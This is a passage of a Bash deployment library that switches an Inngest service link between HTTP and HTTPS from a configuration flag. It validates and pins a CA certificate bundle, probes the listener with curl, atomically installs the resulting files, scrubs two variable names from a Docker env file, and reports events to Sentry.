    payload="$(jq -nc --arg c "$cls" --arg l "$level" --arg d "$detail" --arg t "${TAG:-}" \
      '{message: ("inngest link " + $c), level: $l, platform: "other", logger: "ci-deploy",
        tags: {feature: "ci-deploy", op: "inngest-link", classification: $c},
        extra: {detail: $d, tag: $t}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "INNGEST_LINK: Sentry POST failed" || true
  fi
  return 0
}

# _inngest_link_snap_get <file> <KEY>: sets _IL_N (matching lines) and _IL_VAL (the last value). Returns 2 when the
# snapshot cannot be read (a read error is never an absence).
_inngest_link_snap_get() {
  local line
  _IL_N=0; _IL_VAL=""
  [[ -f "$1" && -r "$1" ]] || return 2
  while IFS= read -r line || [[ -n "$line" ]]; do
    if [[ "$line" == "$2="* ]]; then _IL_N=$((_IL_N + 1)); _IL_VAL="${line#*=}"; fi
  done < "$1" || return 2
  return 0
}

# _inngest_link_validate_ca <base64>: decode and validate 1 or 2 non-CA leaf certificates for NODE_EXTRA_CA_CERTS
# (#10136, #13778 CTO T5); the canonical PEM bundle is left in _IL_CERT (the caller writes it to its own mktemp file).
# Returns 0 valid, 1 invalid (_IL_CERT empty) with _IL_WHY naming the first failed check (fixed token, diagnosable
# without SSH): tool|decode|size|empty|key|count|parse|expired|ca|san|subject. Enforces positive CA:FALSE, no CA:TRUE /
# Certificate Sign / keyCertSign, exact IP-only SAN matching INNGEST_LINK_HTTPS_URL, distinct DER SHA-256 fingerprints
# and distinct Subject DNs when 2 certs are present (preventing OpenSSL X509_STORE DEPTH_ZERO_SELF_SIGNED_CERT collisions),
# size caps (24000 b64 / 16384 decoded B for future ML-DSA), NUL-byte rejection, strictly alternating BEGIN/END
# CERTIFICATE blocks, and canonical openssl x509 re-emission.
_inngest_link_validate_ca() {
  local b64="$1" wd raw raw_size no_nul_size n_begin n_end_any n_cert n_end x509 san_lines san_count expected_ip f i meta fp fp_prev subj subj_prev rc=1
  _IL_WHY=""; _IL_CERT=""
  command -v openssl >/dev/null 2>&1 || { _IL_WHY=tool; return 1; }
  # at most 16 KiB decoded is <= 21846 base64 characters; cap at 24000 b64 (accommodates 2 future ML-DSA certs)
  if (( ${#b64} == 0 || ${#b64} > 24000 )); then _IL_WHY=size; return 1; fi
  wd="$(mktemp -d /tmp/inngest-ca-check.XXXXXX 2>/dev/null)" || { _IL_WHY=tool; return 1; }  # lint-trap-ownership: ok rm -rf on every path below; the unit has PrivateTmp, so an abort leaks nothing outside its namespace
  raw="$wd/raw"
  expected_ip="${INNGEST_LINK_HTTPS_URL:-https://10.0.1.40:8443}"
  expected_ip="${expected_ip#https://}"
  expected_ip="${expected_ip%%[:/]*}"
  [[ -n "$expected_ip" ]] || expected_ip="10.0.1.40"
  while :; do
    printf '%s' "$b64" | base64 -d 2>/dev/null | tr -d '\r' > "$raw" || { _IL_WHY=decode; break; }
    raw_size="$(wc -c < "$raw" 2>/dev/null | tr -d ' ')"
    [[ "$raw_size" -le 16384 ]] || { _IL_WHY=size; break; }
    [[ -s "$raw" ]] || { _IL_WHY=empty; break; }
    no_nul_size="$(tr -d '\0' < "$raw" 2>/dev/null | wc -c | tr -d ' ')"
    [[ "$raw_size" == "$no_nul_size" ]] || { _IL_WHY=parse; break; }
    if grep -q 'PRIVATE KEY' "$raw"; then _IL_WHY=key; break; fi
    n_begin="$(grep -cE '^[[:space:]]*-----BEGIN ' "$raw")" || n_begin=0
    n_end_any="$(grep -cE '^[[:space:]]*-----END ' "$raw")" || n_end_any=0
    n_cert="$(grep -cE '^[[:space:]]*-----BEGIN CERTIFICATE-----[[:space:]]*$' "$raw")" || n_cert=0
    n_end="$(grep -cE '^[[:space:]]*-----END CERTIFICATE-----[[:space:]]*$' "$raw")" || n_end=0
    [[ "$n_begin" == "$n_cert" && "$n_end_any" == "$n_cert" && "$n_end" == "$n_cert" && ( "$n_cert" == 1 || "$n_cert" == 2 ) ]] || { _IL_WHY=count; break; }
    # Strictly alternating BEGIN/END CERTIFICATE extraction (stripping surrounding prose, rejecting nested BEGIN / stray END / unclosed EOF)
    if ! awk -v dir="$wd" '
      /^[[:space:]]*-----BEGIN CERTIFICATE-----[[:space:]]*$/ {
        if (inb) exit 2
        inb = 1; n++; out = dir "/cert-" n ".pem"
      }
      inb {
        sub(/^[[:space:]]+/, ""); sub(/[[:space:]]+$/, "")
        print > out
      }
      /^[[:space:]]*-----END CERTIFICATE-----[[:space:]]*$/ {
        if (!inb) exit 3
        close(out); inb = 0
      }
      END { if (inb || n < 1 || n > 2) exit 4 }
    ' "$raw"; then
      _IL_WHY=parse; break
    fi
    : > "$wd/canon.pem"
    fp_prev=""
    subj_prev=""
    i=1
    while [[ "$i" -le "$n_cert" ]]; do
      f="$wd/cert-$i.pem"
      x509="$(timeout 10 openssl x509 -in "$f" -noout -checkend 0 -ext basicConstraints,keyUsage,subjectAltName 2>/dev/null)" || true
      case "$x509" in
        *"will not expire"*) : ;;
        *"will expire"*) _IL_WHY=expired; break ;;
        *) _IL_WHY=parse; break ;;
      esac
      if grep -qiE 'CA:TRUE|Certificate Sign|keyCertSign' <<< "$x509" || ! grep -qE '^[[:space:]]*CA:FALSE$' <<< "$x509"; then
        _IL_WHY=ca; break
      fi
      san_lines="$(awk '
        /X509v3 Subject Alternative Name:/ { s=1; next }
        s && /^[[:space:]]+/ { gsub(/^[[:space:]]+|[[:space:]]+$/, ""); if ($0 != "") print; next }
        s { exit }
      ' <<< "$x509")"
      san_count="$(printf '%s\n' "$san_lines" | grep -c . || true)"
      if [[ "$san_count" != 1 || "$san_lines" != "IP Address:${expected_ip}" ]]; then
        _IL_WHY=san; break
      fi
      meta="$(timeout 10 openssl x509 -in "$f" -noout -subject -fingerprint -sha256 2>/dev/null)" || meta=""
      subj="$(grep -m1 '^subject=' <<< "$meta" || true)"
      fp="$(grep -im1 -E '^sha(2-)?256 Fingerprint=' <<< "$meta" || true)"
      [[ -n "$fp" && -n "$subj" ]] || { _IL_WHY=parse; break; }
      fp="${fp#*=}"
      subj="$(printf '%s' "$subj" | tr '[:upper:]' '[:lower:]' | tr -s '[:space:]' ' ' | sed 's/^ //; s/ $//')"
      if [[ -n "$fp_prev" && "$fp" == "$fp_prev" ]]; then
        _IL_WHY=count; break
      fi
      if [[ -n "$subj_prev" && "$subj" == "$subj_prev" ]]; then
        _IL_WHY=subject; break
      fi
      fp_prev="$fp"
      subj_prev="$subj"
      timeout 10 openssl x509 -in "$f" >> "$wd/canon.pem" 2>/dev/null || { _IL_WHY=parse; break; }
      i=$((i + 1))
    done
    [[ -z "$_IL_WHY" ]] || break
    _IL_CERT="$(cat "$wd/canon.pem")"
    [[ -n "$_IL_CERT" ]] || { _IL_WHY=parse; break; }
    rc=0
    break
  done
  rm -rf "$wd"
  return "$rc"
}

# _inngest_link_install <content-file> <dest> <mode>: mkdir -p the (deploy-owned, under /mnt/data) directory, remove an EMPTY
# directory sitting at <dest> (what docker creates for a missing bind source; the deploy owns the parent, so it can), then a temp
# file beside the target (install copies the bytes and sets the mode in one step), renamed over it (mv -T never descends into
# a directory). A NON-empty directory at <dest> stays and the rename fails.
_inngest_link_install() {
  local tmp
  mkdir -p "$(dirname "$2")" 2>/dev/null || true
  [[ ! -L "$(dirname "$2")" ]] || return 1
  if [[ -d "$2" && ! -L "$2" ]]; then rmdir "$2" 2>/dev/null || true; fi
  tmp="$(mktemp "$(dirname "$2")/.$(basename "$2").XXXXXX" 2>/dev/null)" || return 1
  if install -m "$3" "$1" "$tmp" 2>/dev/null && mv -fT "$tmp" "$2" 2>/dev/null; then
    return 0
  fi
  rm -f "$tmp"
  return 1
}

# _inngest_link_time_nonzero <t>: classifies ONE curl timer field (time_connect or time_appconnect). Pure: no I/O, never aborts. The ONE
# place a timer is interpreted: the phase helper below and the tcp/tls counters of the attempt loop both call it, so the two can never
# disagree about what a zero or an unreadable timer is (resolver-suite row S6b pins the comma-decimal zero, through mutants M22ab and M22ac;
# row S4 pins the counters, S6 and S6c the unreadable timer).
#   returns 0  a decimal number that is not zero (the stage happened)
#   returns 1  a decimal number that is zero, dot or comma separated, `0.000000` or `0,000000` (the stage never happened)
#   returns 2  not a decimal number (empty, text, an exponent): it says nothing about the stage
_inngest_link_time_nonzero() { # <t>
  local t="${1-}" num='^[0-9]+[.,][0-9]+$' zero='^[0.,]*$'
  if [[ ! "$t" =~ $num ]]; then return 2; fi
  if [[ "$t" =~ $zero ]]; then return 1; fi
  return 0
}

# _inngest_link_selfgate_phase <rc> <code> <time_connect> <time_appconnect>: prints ONE fixed token naming the stage the LAST attempt
# reached (#10934). Pure: no I/O, no side effect, never aborts. The input is what one curl attempt printed, split into fields; this is
# the only code that turns the fields into a STAGE (the timers themselves are read by _inngest_link_time_nonzero, and the attempt loop
# reads only the HTTP code and the verification result for the event). Order matters (rc 124 or an empty line first, then the two exit
# codes that are certain without any timer, then a received HTTP status, then the timers):
#   unknown    rc 124 (the timeout wrapper killed curl: a hang), an empty line, or a timer that is not a decimal number. Never a
#              success-looking token: an unparsable attempt must not read as a stage. The rc 77, rc 60 and validated-status arms run
#              BEFORE the timers are looked at, so a non-numeric timer beside them still reads ca_file, verify or status.
#   ca_file    rc 77 (curl could not use the pinned CA file).
#   verify     rc 60 (the served certificate does not verify against the pinned file; the handshake did not complete, tls is 0).
#   status     a validated three-digit code other than 000 and 200 (TLS verified and an HTTP status other than 200 came back). A 200
#              code with a non-zero rc is a body cut short: it is NOT status, it falls through to the timers and reads request.
#   connect    time_connect is zero (no TCP connection: refused, firewall drop, unreachable).
#   handshake  TCP connected, time_appconnect is zero (the TLS handshake did not complete).
#   request    TLS completed and verified, no HTTP status came back. It does NOT prove a cause: it means only that the certificate is
#              not the problem and the terminator or whatever sits behind it is to be checked. Classified by the timers, never by an
#              rc list, because one wire event prints rc 52 on one curl build and rc 56 on another.
# The rc tests are string compares on purpose (`${1-}` may be empty or a bare word, which `-eq` would evaluate as an arithmetic
# variable name and abort on under `set -u`): keep them string compares.
_inngest_link_selfgate_phase() { # <rc> <code> <tc> <ta>
  local rc="${1-}" code="${2-}" tc="${3-}" ta="${4-}" tcr=0 tar=0
  local c3='^[0-9]{3}$'
  if [[ "$rc" == 124 || -z "$code$tc$ta" ]]; then printf unknown; return 0; fi
  if [[ "$rc" == 77 ]]; then printf ca_file; return 0; fi
  if [[ "$rc" == 60 ]]; then printf verify; return 0; fi
  if [[ "$code" =~ $c3 && "$code" != 000 && "$code" != 200 ]]; then printf status; return 0; fi
  _inngest_link_time_nonzero "$tc" || tcr=$?
  _inngest_link_time_nonzero "$ta" || tar=$?
  if [[ "$tcr" -eq 2 || "$tar" -eq 2 ]]; then printf unknown; return 0; fi
  if [[ "$tcr" -eq 1 ]]; then printf connect; return 0; fi
  if [[ "$tar" -eq 1 ]]; then printf handshake; return 0; fi
  printf request
}

# _inngest_link_selfgate <cafile>: success = TLS verified against the pinned file AND a 200, decided from curl's exit code and the first
# token of its write-out line alone, before any other field is looked at (a short or odd line from a healthy listener can never fail the
# gate). Every attempt prints one line of four space-separated fields: the HTTP code, the TCP connect time, the TLS handshake time and
# curl's certificate verification result. They feed ONE failure event, never a value of their own:
#   INNGEST_LINK: class=selfgate_failed level=error rc=<n> http=<ddd|none> attempts=<n> phase=<token> tcp=<n> tls=<n> verify=<n>
#   rc, http  the LAST attempt's curl exit code and HTTP code (http from the validated three-digit token, else none).
#   phase     the stage the LAST attempt reached (see _inngest_link_selfgate_phase). Read it together with rc: when tcp=0 only rc tells
#             rc 7 (refused) from rc 28 (a drop).
#   tcp, tls  how many of ALL attempts printed a non-zero TCP connect time and a non-zero TLS handshake time, each clamped to 0-99;
#             attempts= is the denominator. They show a listener that changed state between tries, which phase (last attempt only)
#             hides. An attempt whose own timer field is not a decimal number adds nothing, so unknown with tcp=0 tls=0 is not
#             "connect failed".
#   verify    0 unless phase=verify, then the last attempt's verification result clamped to 0-99 (18 the served certificate is not the
#             pinned one, 10 expired, 1 name mismatch; the raw value is 1 after a handshake or CA file failure, so it is suppressed).
# Reading rule: phase=request means only that TLS verified and no HTTP response came back; check the terminator and its upstream, not
# the certificate. It does not establish which of them failed. No -k and no second probe: the verdict path is the same one curl.
_inngest_link_selfgate() { # <cafile>: no -k, no --capath; success = TLS verified against the pinned file AND 200
  local i=1 max="${INNGEST_LINK_SELFGATE_ATTEMPTS:-3}" out code tc ta ver rc=0
  local phase=unknown http=none vv=0 tcpn=0 tlsn=0
  local c3='^[0-9]{3}$'
  case "$max" in '' | *[!0-9]*) max=3 ;; esac
  while :; do
    rc=0
    out="$(timeout 20 curl --disable --noproxy '*' --proto '=https' --proto-redir '=https' -s -o /dev/null -w '%{http_code} %{time_connect} %{time_appconnect} %{ssl_verify_result}' --connect-timeout 5 --max-time 10 \
      --cacert "$1" "$INNGEST_LINK_HTTPS_URL/health" 2>/dev/null)" || rc=$?
    code=""; tc=""; ta=""; ver=""
    IFS=' ' read -r code tc ta ver <<< "$out" || true
    if [[ "$rc" -eq 0 && "$code" == 200 ]]; then return 0; fi
    phase="$(_inngest_link_selfgate_phase "$rc" "$code" "$tc" "$ta")"
    if _inngest_link_time_nonzero "$tc"; then tcpn=$((tcpn + 1)); fi
    if _inngest_link_time_nonzero "$ta"; then tlsn=$((tlsn + 1)); fi
    http=none
    if [[ "$code" =~ $c3 ]]; then http="$code"; fi
    vv=0
    if [[ "$phase" == verify ]]; then vv="$(_inngest_link_count99 "${ver%% *}")"; fi
    if [[ "$i" -ge "$max" ]]; then break; fi
    sleep 2
    i=$((i + 1))
  done
  INNGEST_LINK_SELFGATE_PHASE="$phase"
  inngest_link_event selfgate_failed error "rc=$rc http=$http attempts=$i phase=$phase tcp=$(_inngest_link_count99 "$tcpn") tls=$(_inngest_link_count99 "$tlsn") verify=$vv"
  return 1
}

# _inngest_link_last_scheme: sets _IL_PREV to https|http from $INNGEST_LINK_DIR/last-scheme, else empty. A regular file (never a
# symlink), <= 16 bytes, whose WHOLE content is exactly one of the two tokens; anything else reads as "unknown" (no event).
_inngest_link_last_scheme() {
  local f="$INNGEST_LINK_DIR/last-scheme" content=""
  _IL_PREV=""
  [[ -f "$f" && ! -L "$f" && -r "$f" ]] || return 0
  [[ "$(wc -c < "$f" 2>/dev/null | tr -d ' ')" -le 16 ]] || return 0
  content="$(cat "$f" 2>/dev/null)" || return 0
  case "$content" in https | http) _IL_PREV="$content" ;; esac
  return 0
}

resolve_inngest_link() {
  local snap="${1:-}" flag="" now epoch ca_dest ca_env_dest b64="" cand="" try=1 scheme url cacert
  local proj_n proj_v cfg_n cfg_v scope_verified=1
  INNGEST_BASE_URL_RESOLVED=""; INNGEST_LINK_STATE=""; INNGEST_LINK_REASON=""; INNGEST_LINK_CA_STRICT=0; INNGEST_LINK_PENDING_SCHEME=""; INNGEST_LINK_PENDING_CA_RESET=0
  INNGEST_LINK_SELFGATE_PHASE=""
  ca_dest="$INNGEST_LINK_DIR/inngest-ca.pem"
  ca_env_dest="$INNGEST_LINK_DIR/inngest-link.env"

  # 1. the snapshot: readable, the flag read from it, and its scope (when it names one) soleur/prd
  _inngest_link_snap_get "$snap" INNGEST_LINK_TLS || { INNGEST_LINK_REASON=inngest_link_snapshot_unreadable; inngest_link_event snapshot_unreadable error; return 1; }
  if [[ "$_IL_N" -gt 1 ]]; then INNGEST_LINK_REASON=inngest_link_flag_invalid; inngest_link_event flag_invalid error "lines=$_IL_N"; return 1; fi
  flag="$_IL_VAL"
  _inngest_link_snap_get "$snap" DOPPLER_PROJECT || { INNGEST_LINK_REASON=inngest_link_snapshot_unreadable; inngest_link_event snapshot_unreadable error; return 1; }
  proj_n="$_IL_N"; proj_v="$_IL_VAL"
  _inngest_link_snap_get "$snap" DOPPLER_CONFIG || { INNGEST_LINK_REASON=inngest_link_snapshot_unreadable; inngest_link_event snapshot_unreadable error; return 1; }
  cfg_n="$_IL_N"; cfg_v="$_IL_VAL"
  # a line that is PRESENT and wrong (or repeated) is a mis-bound token: always a hard failure
  if [[ "$proj_n" -gt 1 || ( "$proj_n" == 1 && "$proj_v" != soleur ) ]]; then INNGEST_LINK_REASON=inngest_link_scope_mismatch; inngest_link_event scope_mismatch error "field=project"; return 1; fi
  if [[ "$cfg_n" -gt 1 || ( "$cfg_n" == 1 && "$cfg_v" != prd ) ]]; then INNGEST_LINK_REASON=inngest_link_scope_mismatch; inngest_link_event scope_mismatch error "field=config"; return 1; fi
  # a line that is ABSENT cannot be judged: with the flag set the scope is unverifiable, so a flagged fleet fails closed
  if [[ "$proj_n" == 0 || "$cfg_n" == 0 ]]; then
    if [[ -n "$flag" ]]; then INNGEST_LINK_REASON=inngest_link_scope_mismatch; inngest_link_event scope_mismatch error "field=unverified"; return 1; fi
    # flag absent: indistinguishable from "never flipped" unless the host remembers it ran https (a legitimate off has a verified scope)
    _inngest_link_last_scheme
    if [[ "$_IL_PREV" == https ]]; then INNGEST_LINK_REASON=inngest_link_scope_mismatch; inngest_link_event scope_mismatch error "field=unverified previous=https"; return 1; fi
    scope_verified=0
    inngest_link_event scope_unverified warning "project_lines=$proj_n config_lines=$cfg_n action=http_default"
  fi

  # 2. the flag -> a state (enum), never a value
  if [[ -z "$flag" ]]; then
    INNGEST_LINK_STATE=http_default
  elif [[ "$flag" == 1 ]]; then
    INNGEST_LINK_STATE=https_flag
  elif [[ "$flag" =~ ^pending:([0-9]{1,10})$ ]]; then
    epoch=$((10#${BASH_REMATCH[1]}))
    now="$(date +%s)"
    if (( epoch > now + 1860 )); then
      INNGEST_LINK_REASON=inngest_link_flag_invalid; inngest_link_event flag_invalid error "pending_epoch=future"; return 1
    elif (( now >= epoch + 1800 )); then
      INNGEST_LINK_STATE=http_lease_expired
      inngest_link_event lease_expired warning "age_secs=$(( now - epoch )) action=http_default"
    else
      INNGEST_LINK_STATE=https_pending
    fi
  else
    INNGEST_LINK_REASON=inngest_link_flag_invalid; inngest_link_event flag_invalid error "len=${#flag}"; return 1
  fi
  case "$INNGEST_LINK_STATE" in https_flag | https_pending) INNGEST_LINK_CA_STRICT=1 ;; esac

  # 3. the CA file. http: only the bind-source placeholder, nothing read or validated. https: read, validate, self-gate the
  #    CANDIDATE, install last.
  cand="$(mktemp /tmp/inngest-ca-cand.XXXXXX 2>/dev/null)" || cand=""  # lint-trap-ownership: ok rm -f on every path below; PrivateTmp bounds an abort leak
  if [[ "$INNGEST_LINK_CA_STRICT" != 1 ]]; then
    if [[ -f "$ca_dest" && ! -L "$ca_dest" && ! -s "$ca_dest" ]]; then
      :   # already an empty regular file (an earlier placeholder): left as it is
    elif [[ -f "$ca_dest" && ! -L "$ca_dest" ]]; then
      # a NON-empty regular file: the pinned CA of an earlier https deploy, now off. It is NOT touched here: the previous https
      # container is still the live one (through the canary and the cron drain) and a bind mount of a host path is re-resolved on
      # every container restart, so an empty file now would break an OOM/crash restart of it. The reset is staged (verified
      # scope only) and performed by inngest_link_commit_scheme once the new container started.
      if [[ "$scope_verified" == 1 ]]; then INNGEST_LINK_PENDING_CA_RESET=1; fi
    elif [[ -z "$cand" ]] || ! _inngest_link_install "$cand" "$ca_dest" 0644; then
      # missing, a symlink or an empty directory: none of these can hold a trust anchor (installers never create a symlink; an
      # empty directory has no bytes), so the empty placeholder replaces them right away - docker must find a FILE at the path
      inngest_link_event ca_unwritable warning "dir=$INNGEST_LINK_DIR action=continue"
    fi
    rm -f "$cand"
  else
    # the snapshot already carries INNGEST_TLS_CA (soleur/prd): no extra Doppler call; otherwise read it, retried
    _inngest_link_snap_get "$snap" INNGEST_TLS_CA || true
    if [[ "$_IL_N" == 1 && -n "$_IL_VAL" ]]; then
      b64="$_IL_VAL"
    else
      while :; do
        if _doppler_get_observed INNGEST_TLS_CA b64; then break; fi
        b64=""
        if [[ "$try" -ge 3 ]]; then break; fi
        try=$((try + 1)); sleep 2
      done
      if [[ -z "$b64" ]]; then
        rm -f "$cand"
        INNGEST_LINK_REASON=inngest_link_ca_unavailable
        inngest_link_event ca_unavailable error "rc=${CRED_RC:-?} empty=${CRED_EMPTY:-?} attempts=$try"
        return 1
      fi
    fi
    if [[ -z "$cand" ]]; then
      INNGEST_LINK_REASON=inngest_link_write_failed; inngest_link_event write_failed error "file=ca_candidate"; return 1
    fi
    if ! _inngest_link_validate_ca "$b64" || ! printf '%s\n' "$_IL_CERT" > "$cand"; then
      rm -f "$cand"
      INNGEST_LINK_REASON=inngest_link_ca_invalid; inngest_link_event ca_invalid error "b64_len=${#b64} why=${_IL_WHY:-unknown}"; return 1
    fi
    # 4. the self-gate against the CANDIDATE (the pinned bytes against the real listener, from the host OUTPUT chain), BEFORE install
    if ! _inngest_link_selfgate "$cand"; then rm -f "$cand"; INNGEST_LINK_REASON=inngest_link_selfgate_failed; return 1; fi
    if ! _inngest_link_install "$cand" "$ca_dest" 0644; then
      rm -f "$cand"
      INNGEST_LINK_REASON=inngest_link_write_failed; inngest_link_event write_failed error "file=ca"; return 1
    fi
    rm -f "$cand"
  fi

  # 5. the outputs: URL and link env from enum branches and constants only
  case "$INNGEST_LINK_STATE" in
    https_flag | https_pending) url="$INNGEST_LINK_HTTPS_URL"; scheme=https; cacert="$ca_dest" ;;
    *) url="$INNGEST_LINK_HTTP_URL"; scheme=http; cacert="" ;;
  esac
  cand="$(mktemp /tmp/inngest-link-env.XXXXXX 2>/dev/null)" || cand=""  # lint-trap-ownership: ok rm -f on every path below; PrivateTmp bounds an abort leak
  if [[ -z "$cand" ]] \
     || ! printf 'INNGEST_LINK_URL=%s\nINNGEST_LINK_SCHEME=%s\nINNGEST_LINK_CACERT=%s\n' "$url" "$scheme" "$cacert" > "$cand" \
     || ! _inngest_link_install "$cand" "$ca_env_dest" 0644; then
    rm -f "$cand"
    if [[ "$INNGEST_LINK_CA_STRICT" == 1 ]]; then
      INNGEST_LINK_REASON=inngest_link_write_failed; inngest_link_event write_failed error "file=link_env"; return 1
    fi
    inngest_link_event link_env_unwritable warning "dir=$INNGEST_LINK_DIR action=continue"
  fi
  rm -f "$cand"

  # 6. the downgrade memory: a host that last ran https and now resolves http (verified scope) is signalled, never failed here.
  #    The scheme is only STAGED (INNGEST_LINK_PENDING_SCHEME): inngest_link_commit_scheme records it once the container started,
  #    and never on a run whose scope was unverified.
  _inngest_link_last_scheme
  if [[ "$scheme" == http && "$_IL_PREV" == https ]]; then
    inngest_link_event https_to_http warning "state=$INNGEST_LINK_STATE previous=https"
  fi
  if [[ "$scope_verified" == 1 ]]; then INNGEST_LINK_PENDING_SCHEME="$scheme"; fi
  INNGEST_BASE_URL_RESOLVED="$url"
  inngest_link_event resolved info "state=$INNGEST_LINK_STATE scheme=$scheme"
  return 0
}

# inngest_link_commit_scheme: record the staged scheme in $INNGEST_LINK_DIR/last-scheme (atomic). Called once, right after the
# production container started (the point where the scheme was actually deployed); a failed canary, an aborted deploy or a
# scope-unverified run leaves the file untouched. Best effort: never fails the deploy.
inngest_link_commit_scheme() {
  local cand=""
  # the staged on->off reset of the stale pinned CA (http arm, verified scope): atomic, a new inode, so the container that just
  # started keeps the bytes it mounted (harmless in http mode) while every FUTURE container start mounts the empty file
  if [[ "$INNGEST_LINK_PENDING_CA_RESET" == 1 ]]; then
    INNGEST_LINK_PENDING_CA_RESET=0
    cand="$(mktemp /tmp/inngest-ca-reset.XXXXXX 2>/dev/null)" || cand=""  # lint-trap-ownership: ok rm -f on every path below; PrivateTmp bounds an abort leak
    if [[ -z "$cand" ]] || ! _inngest_link_install "$cand" "$INNGEST_LINK_DIR/inngest-ca.pem" 0644; then
      inngest_link_event ca_reset_failed warning "dir=$INNGEST_LINK_DIR action=continue"
    fi
    rm -f "$cand"
  fi
  [[ "$INNGEST_LINK_PENDING_SCHEME" == https || "$INNGEST_LINK_PENDING_SCHEME" == http ]] || return 0
  cand="$(mktemp /tmp/inngest-link-scheme.XXXXXX 2>/dev/null)" || cand=""  # lint-trap-ownership: ok rm -f on every path below; PrivateTmp bounds an abort leak
  if [[ -z "$cand" ]] || ! printf '%s\n' "$INNGEST_LINK_PENDING_SCHEME" > "$cand" || ! _inngest_link_install "$cand" "$INNGEST_LINK_DIR/last-scheme" 0644; then
    inngest_link_event last_scheme_unwritable warning "dir=$INNGEST_LINK_DIR action=continue"
  fi
  rm -f "$cand"
  INNGEST_LINK_PENDING_SCHEME=""
  return 0
}

# inngest_link_scrub_env_file (#10136): remove every line that names INNGEST_BASE_URL or NODE_EXTRA_CA_CERTS from <env-file>, so the `-e`
# flags of the canary and prod `docker run`s are the ONLY source of those two names. Docker keeps BOTH entries in Config.Env when a key
# is in the --env-file and on a -e flag (the -e value wins when the process starts, but `docker inspect` lists both), so a Doppler
# snapshot that pins INNGEST_BASE_URL (the likely case; unconfirmed) made the canary's strict inspect check count 2. The name prefix class tolerates ANY non-name byte
# (a space, a no-break space, a BOM) because Docker trims leading whitespace itself and `[[:space:]]` under LC_ALL=C is ASCII only;
# a bare-name line goes too (Docker would resolve it from its own environment); lookalikes (INNGEST_BASE_URL_EXTRA, XINNGEST_BASE_URL)
# survive. A name ends at the first byte outside [A-Za-z0-9_.-]: Docker reads `INNGEST_BASE_URL.bak` and `INNGEST_BASE_URL-X` as other
# variables (measured, docker-evidence.md), so they survive, while other punctuation after the name (`:`, `/`) is over-removed, and so is a
# `.` or `-` BEFORE the name; all harmless in practice (nothing sets such names) and counted. A comment line that names the variable is dropped too.
# Every grep runs as `LC_ALL=C grep -a`: under a UTF-8 locale `grep -v` silently drops a line with an invalid byte, and a NUL
# byte makes grep print nothing for a "binary" file, both with rc 0. Order: count, write the kept lines to a temp file, check conservation
# (kept + removed = total) and recount the pattern on the temp file (0), and only then rename over the original, so every failure
# leaves <env-file> byte-identical. The temp name is held in _gak_tmp, which the deploy EXIT trap already removes (the overlay's merge
# uses the same variable, with its own `.gak.` template). Kept lines are byte-exact, the file stays mode 0600 (mktemp), a final newline is
# guaranteed on a rewrite. Events carry counts and a fixed stage token only. Returns 0, or 1 with INNGEST_LINK_REASON=inngest_env_scrub_failed.
# Call it directly (never as `x=$(...)`: a subshell would discard _gak_tmp). The caller decides what a failure means. Another reader of the
# file after this point, `_cred_redact_env_values` (error-tail redaction), simply loses these two non-secret values from its literal set.
# The overlay (`overlay_github_app_key`) runs first and refuses a plainly spelled NODE_* name, so a pinned NODE_EXTRA_CA_CERTS reaches this
# scrub only through spellings the overlay's match misses (a no-break-space or BOM prefix). Keep the names in
# step with REQUIRED_ENV in lib/docker-run-tuple.py and with the two `^NAME=` counts in inngest_link_canary_check (resolver-suite row L8 pins all three).
INNGEST_LINK_SCRUB_RE='^[^A-Za-z0-9_]*(INNGEST_BASE_URL|NODE_EXTRA_CA_CERTS)([^A-Za-z0-9_.-]|$)'
_inngest_link_scrub_fail() { # <stage: read|write|recount>
  if [[ -n "${_gak_tmp:-}" ]]; then rm -f "$_gak_tmp"; fi
  _gak_tmp=
  INNGEST_LINK_REASON=inngest_env_scrub_failed
  inngest_link_event env_scrub_failed error "stage=$1"
}
_inngest_link_count99() { # <n>: a fixed integer 0-99 for an event field (non-numeric reads 0); never aborts, whatever it is handed
  local s="${1-}"
  case "$s" in '' | *[!0-9]*) printf '0'; return 0 ;; esac
  s="${s#"${s%%[!0]*}"}"
  if [[ "${#s}" -gt 2 ]]; then printf '99'; else printf '%s' "${s:-0}"; fi
}
inngest_link_scrub_env_file() { # <env-file>
  local f="$1" n=0 total=0 kept=0 left=0 rc=0
  _gak_tmp=
  INNGEST_LINK_REASON=""
  n="$(LC_ALL=C grep -a -c -E -- "$INNGEST_LINK_SCRUB_RE" "$f" 2>/dev/null)" || rc=$?
  if [[ "$rc" -gt 1 ]]; then _inngest_link_scrub_fail read; return 1; fi
  case "$n" in '' | *[!0-9]*) n=0 ;; esac
  if [[ "$n" -eq 0 ]]; then return 0; fi
  total="$(LC_ALL=C grep -a -c '' "$f" 2>/dev/null)" || true
  case "$total" in '' | *[!0-9]*) total=0 ;; esac
  _gak_tmp="$(mktemp "$f.scrub.XXXXXX" 2>/dev/null)" || { _gak_tmp=; _inngest_link_scrub_fail write; return 1; }
  rc=0
  LC_ALL=C grep -a -v -E -- "$INNGEST_LINK_SCRUB_RE" "$f" > "$_gak_tmp" 2>/dev/null || rc=$?
  if [[ "$rc" -gt 1 ]]; then _inngest_link_scrub_fail write; return 1; fi
  kept="$(LC_ALL=C grep -a -c '' "$_gak_tmp" 2>/dev/null)" || true
  case "$kept" in '' | *[!0-9]*) kept=0 ;; esac
  if [[ $((kept + n)) -ne "$total" ]]; then _inngest_link_scrub_fail write; return 1; fi
  left="$(LC_ALL=C grep -a -c -E -- "$INNGEST_LINK_SCRUB_RE" "$_gak_tmp" 2>/dev/null)" || true
  case "$left" in '' | *[!0-9]*) left=1 ;; esac
  if [[ "$left" -ne 0 ]]; then _inngest_link_scrub_fail recount; return 1; fi
  if ! mv -f "$_gak_tmp" "$f"; then _inngest_link_scrub_fail write; return 1; fi
  _gak_tmp=
  inngest_link_event env_scrubbed info "removed=$(_inngest_link_count99 "$n")"
  return 0
}

# inngest_link_canary_check (#10136, canary layer 5 of canary-probe-set.md): the container-level proof, run against the CANARY
# before promotion and ONLY when the resolver chose https (the host-side self-gate proves the host OUTPUT path and the pinned
# bytes, never container egress or Node trust). Five checks: (1) `docker inspect` shows the canary was handed exactly the https
# URL and the CA path; (2) one in-container fetch of THAT URL (`/health`, and `/v1/events?limit=1` with the hashed-signing-key
